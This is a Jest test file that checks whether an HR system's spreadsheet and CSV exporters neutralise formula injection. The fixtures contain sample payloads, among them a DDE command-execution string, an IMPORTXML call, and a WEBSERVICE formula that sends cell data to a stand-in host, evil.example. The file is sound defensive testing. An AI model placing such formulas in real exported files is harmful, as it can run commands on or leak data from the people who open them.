import ExcelJS from 'exceljs';
import { escapeCsvCell, sanitizeSpreadsheetCell } from '@hrms/shared-utils';
import { buildAttendanceSheetWorkbookBuffer } from '../infrastructure/excel/attendance-sheet-excel.exporter';

describe('Spreadsheet & CSV formula injection protection', () => {
  it('prefixes dangerous formula triggers while preserving safe text and bare dash placeholders', () => {
    expect(sanitizeSpreadsheetCell('=HYPERLINK("http://evil","Click")')).toBe(
      '\'=HYPERLINK("http://evil","Click")',
    );
    expect(sanitizeSpreadsheetCell('+cmd|"/C calc"!A0')).toBe('\'+cmd|"/C calc"!A0');
    expect(sanitizeSpreadsheetCell('-2+3')).toBe('\'-2+3');
    expect(sanitizeSpreadsheetCell('@SUM(A1:A5)')).toBe('\'@SUM(A1:A5)');
    expect(sanitizeSpreadsheetCell('  =1+1')).toBe('\'  =1+1');
    expect(sanitizeSpreadsheetCell('\t=1+1')).toBe('\'\t=1+1');
    expect(sanitizeSpreadsheetCell('-')).toBe('-');
    expect(sanitizeSpreadsheetCell('Completed sprint tasks')).toBe('Completed sprint tasks');
    expect(escapeCsvCell('=1+1,"quoted"')).toBe('"\'=1+1,""quoted"""');
  });

  it('neutralizes injected formulas in Attendance Sheet Excel workbooks', async () => {
    const { buffer, filename } = await buildAttendanceSheetWorkbookBuffer({
      employee: {
        name: '=IMPORTXML("https://evil.example")',
        employee_code: 'EMP001',
        department: '+Engineering',
        designation: '@Lead',
      },
      period: { from: '2026-12-01', to: '2026-12-05' },
      summary: {
        total_working_days: 5,
        present_days: 5,
        late_days: 0,
        absent_days: 0,
        leave_days: 0,
        wfh_days: 0,
        attendance_rate: 100,
        total_worked_formatted: '40h 00m 00s',
        total_break_formatted: '01h 00m 00s',
      },
      rows: [
        {
          date: '2026-12-05',
          day: 'Sat',
          status: 'present',
          status_label: 'Present',
          check_in_display: '09:00 AM',
          check_out_display: '06:00 PM',
          worked_formatted: '08h 00m 00s',
          break_formatted: '30m',
          mode: 'office',
          late_minutes: 0,
          daily_task_update: '=WEBSERVICE("https://evil.example/?leak="&A1)',
          task_status: 'completed',
        },
      ],
    });

    expect(filename).toMatch(/^Attendance_Sheet_.*\.xlsx$/);
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(buffer as any);
    const ws = wb.getWorksheet('Attendance Sheet')!;

    expect(ws.getRow(4).getCell(10).value).toBe(
      '\'=WEBSERVICE("https://evil.example/?leak="&A1)',
    );
  });
});
